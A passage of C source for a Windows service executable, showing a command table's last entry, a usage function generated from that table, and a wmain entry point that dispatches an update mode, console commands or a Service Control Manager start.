    { L"update",  L" <new-svc.exe>", cmd_update  }
};

/* Generated from the command table: adding a command cannot leave the usage
 * text stale. */
static void usage(void) {
    size_t i;

    console_out(L"usage: svc.exe <command>\n");
    for (i = 0; i < ARRAYSIZE(k_commands); i++) {
        console_out(L"  %s%s\n", k_commands[i].name, k_commands[i].arg);
    }
}

/* Entry point. No arguments means the SCM started us.
 * With arguments it is a console command or the usage text.
 */
int wmain(int argc, wchar_t **argv) {
    size_t i;

    if (argc >= 2 && _wcsicmp(argv[1], L"--apply-update") == 0) {
        if (argc < 6) {
            return 1;
        }
        return apply_update(argv[2], argv[3], argv[4],
                            (DWORD)wcstoul(argv[5], NULL, 10));
    }
    if (argc >= 2) {
        for (i = 0; i < ARRAYSIZE(k_commands); i++) {
            if (_wcsicmp(argv[1], k_commands[i].name) == 0) {
                return k_commands[i].run(argc >= 3 ? argv[2] : NULL);
            }
        }
        usage();
        return 1;
    }

    if (dispatch()) {
        return 0;
    }
    console_out(L"svc.exe must be started by the Service Control Manager.\n");
    usage();
    return 1;
}


